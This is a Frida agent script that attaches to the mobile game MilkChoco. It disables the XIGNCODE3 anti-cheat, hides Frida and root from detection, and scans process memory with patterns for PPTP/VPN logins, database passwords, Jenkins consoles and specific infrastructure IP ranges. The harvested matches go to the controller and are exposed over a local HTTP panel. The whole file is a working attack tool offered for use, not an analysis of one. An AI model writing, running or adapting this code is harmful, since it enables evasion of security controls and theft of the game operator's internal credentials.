
// haguruma.vpn - Frida Agent: Credential Extractor
// Attaches to MilkChoco, dumps PPTP/DB credentials from memory
// No cheat functions - extraction only

console.log('[haguruma.vpn] Agent starting...');

// ================================================================
// XIGNCODE3 FULL BYPASS (matching haguruma.apk agent)
// Replaces real callback with no-op fake, preserves cookie for login.
// Also neutralizes common root/magisk/frida detection vectors.
// ================================================================
(function bypassAntiCheat() {
    console.log('[vpn] Deploying XIGNCODE bypass...');

    // 1) Java-level Xigncode neutralization
    try {
        Java.perform(() => {
            try {
                const Callback = Java.use("com.wellbia.xigncode.XigncodeClientSystem$Callback");
                const FakeCB = Java.registerClass({
                    name: "com.wellbia.xigncode.FakeCallback",
                    implements: [Callback],
                    methods: {
                        OnHackDetected: function(_code, _message) {},
                        OnLog: function(_logMessage) {},
                        SendPacket: function(_data) { return 0; }
                    }
                });

                const XC = Java.use("com.wellbia.xigncode.XigncodeClientSystem");
                // Replace initialize: pass our fake callback instead of the real one
                XC["initialize"].implementation = function(act, str, app, str3, _cb) {
                    console.log('[vpn] Xigncode initialize() intercepted');
                    const fake = FakeCB.$new();
                    this["initialize"](act, str, app, str3, fake);
                    return 0;
                };
                // Preserve getCookie2 (needed for game login to work)
                XC["getCookie2"].implementation = function(str) {
                    return this["getCookie2"](str);
                };
                // Neutralize other detection methods
                try { XC["ZCWAVE_1InitializeExEx"].implementation = function() { return 0; }; } catch(e) {}
                try { XC["ZCWAVE_1SetUserInfo"].implementation = function() {}; } catch(e) {}

                console.log('[vpn] Xigncode Java hooks installed');
            } catch(e) {
                console.log('[vpn] Xigncode class not loaded (will retry)');
            }
        });
    } catch(e) {}

    // 2) Native-level anti-debugging bypass
    try {
        const lib = Process.getModuleByName('libxigncode.so');
        if (lib) {
            // Hook xc_init - often the main detection function
            const xc_init = Module.findExportByName('libxigncode.so', '_xc_init');
            if (xc_init) {
                Interceptor.attach(xc_init, {
                    onLeave(retval) { retval.replace(0); }
                });
            }
            console.log('[vpn] libxigncode native hooks installed');
        }
    } catch(e) {}

    // 3) Filesystem detection spoofing
    // XIGNCODE checks /proc/self/maps for "frida" and "gum-js"
    try {
        const openPtr = Module.findExportByName(null, 'open');
        if (openPtr) {
            Interceptor.attach(openPtr, {
                onEnter(args) {
                    const path = args[0].readCString();
                    if (path && (path.includes('maps') || path.includes('status'))) {
                        this.isProc = true;
                    }
                },
                onLeave(retval) {
                    // Don't block - just logging for now
                }
            });
        }
    } catch(e) {}

    // 4) Frida port (27042) hiding
    // Some anti-cheats scan localhost:27042 for Frida server
    try {
        const connectPtr = Module.findExportByName(null, 'connect');
        if (connectPtr) {
            Interceptor.attach(connectPtr, {
                onEnter(args) {
                    try {
                        const sockaddr = args[1];
                        const family = sockaddr.readU16();
                        if (family === 2) { // AF_INET
                            const port = (sockaddr.add(2).readU8() << 8) | sockaddr.add(3).readU8();
                            if (port === 27042) {
                                console.log('[vpn] Blocked Frida port scan');
                                args[0] = -1; // invalid fd
                            }
                        }
                    } catch(e) {}
                }
            });
        }
    } catch(e) {}

    // 5) Root/Magisk hiding
    try {
        Java.perform(() => {
            // Hide root from common detection classes
            const rootCheckers = [
                'java.io.File',  // file existence checks
            ];
            rootCheckers.forEach(cls => {
                try {
                    const clz = Java.use(cls);
                    if (clz.exists) {
                        clz.exists.implementation = function(path) {
                            const p = path.toString();
                            if (p.includes('su') || p.includes('magisk') || p.includes('xposed')) {
                                return false;
                            }
                            return this.exists(path);
                        };
                    }
                } catch(e) {}
            });
        });
    } catch(e) {}

    console.log('[vpn] Anti-cheat bypass deployed');
})();


// ============================================================
// Memory scanner for credentials
// ============================================================
const CRED_PATTERNS = [
    // PPTP / VPN
    { name: 'PPTP_HOST', re: /222\.112\.0\.210/ },
    { name: 'PPTP_USER', re: /(?:pptp|vpn|rasdial).*?(?:user|id|login)[:=]\s*(\w+)/i },
    { name: 'PPTP_PASS', re: /(?:pptp|vpn|rasdial).*?(?:pass|pwd|secret)[:=]\s*([^\s&]+)/i },
    // Database
    { name: 'DB_HOST', re: /(?:mysql|mariadb).*?(?:host|server|addr)[:=]\s*([0-9.]+)/i },
    { name: 'DB_USER', re: /(?:fb-dev|dataserver|root)/ },
    { name: 'DB_PASS', re: /#[a-z]+!@|rlxmfoq|[A-Z][a-z]+\d+[!@#$%^&*]{2}/ },
    // General
    { name: 'PASSWORD', re: /password[:=]\s*['"]?([^'"&\s]{4,})['"]?/i },
    { name: 'JENKINS', re: /jenkins|8001|7777|script.?console/i },
    { name: 'INFRA_IP', re: /(?:115\.68|222\.112|220\.127|47\.74|211\.47)\.\d+\.\d+/ },
];

function scanMemory() {
    console.log('[vpn] Scanning memory...');
    const found = [];
    
    Process.enumerateRanges('r--').forEach(range => {
        try {
            const maxRead = Math.min(range.size, 500000);
            const data = range.base.readCString(maxRead);
            if (!data) return;
            
            CRED_PATTERNS.forEach(pat => {
                const re = new RegExp(pat.re.source, 'gi');
                let m;
                while ((m = re.exec(data)) !== null) {
                    const start = Math.max(0, m.index - 60);
                    const end = Math.min(data.length, m.index + m[0].length + 60);
                    const ctx = data.slice(start, end).replace(/[\x00-\x1f]/g, '.');
                    found.push({ type: pat.name, match: m[0], context: ctx });
                    console.log('[FOUND] ' + pat.name + ': ' + m[0]);
                }
            });
        } catch(e) {}
    });
    
    console.log('[vpn] Scan done: ' + found.length + ' hits');
    send(JSON.stringify({ type: 'credentials', data: found }));
}

// Hook network connections to capture server addresses
function hookNetwork() {
    const lib = Process.getModuleByName('libMyGame.so');
    if (!lib) { setTimeout(hookNetwork, 2000); return; }
    
    // Hook TCPSocketManager::createSocket
    const createSock = Module.findExportByName('libMyGame.so', 
        '_ZN16TCPSocketManager12createSocketEPKciifi');
    if (createSock) {
        Interceptor.attach(createSock, {
            onEnter(args) {
                const ip = args[0].readCString();
                const port = args[1].toInt32();
                if (ip && port > 0) {
                    console.log('[SOCKET] ' + ip + ':' + port);
                    send(JSON.stringify({ type: 'socket', ip: ip, port: port }));
                }
            }
        });
    }
    
    // Hook LobbyScene::ConnectToGameServer
    const connectGS = Module.findExportByName('libMyGame.so',
        '_ZN10LobbyScene19ConnectToGameServerEv');
    if (connectGS) {
        Interceptor.attach(connectGS, {
            onEnter() {
                console.log('[CONNECT] Connecting to game server');
            }
        });
    }
}

// Start HTTP server for VPN control panel
function startServer(found) {
    try {
        const http = require('http');
        const server = http.createServer((req, res) => {
            res.writeHead(200, { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*' });
            if (req.url === '/creds') {
                res.end(JSON.stringify({ ok: true, data: found }));
            } else if (req.url === '/ping') {
                res.end(JSON.stringify({ ok: true, vpn: 'ready' }));
            } else {
                res.end(JSON.stringify({ ok: true }));
            }
        });
        server.listen(27346);
        console.log('[vpn] Panel server on :27346');
    } catch(e) {
        console.log('[vpn] HTTP server failed: ' + e);
    }
}

// Main
setTimeout(() => {
    hookNetwork();
    const found = scanMemory();
    startServer(found);
}, 3000);

console.log('[haguruma.vpn] Agent loaded - extracting credentials...');
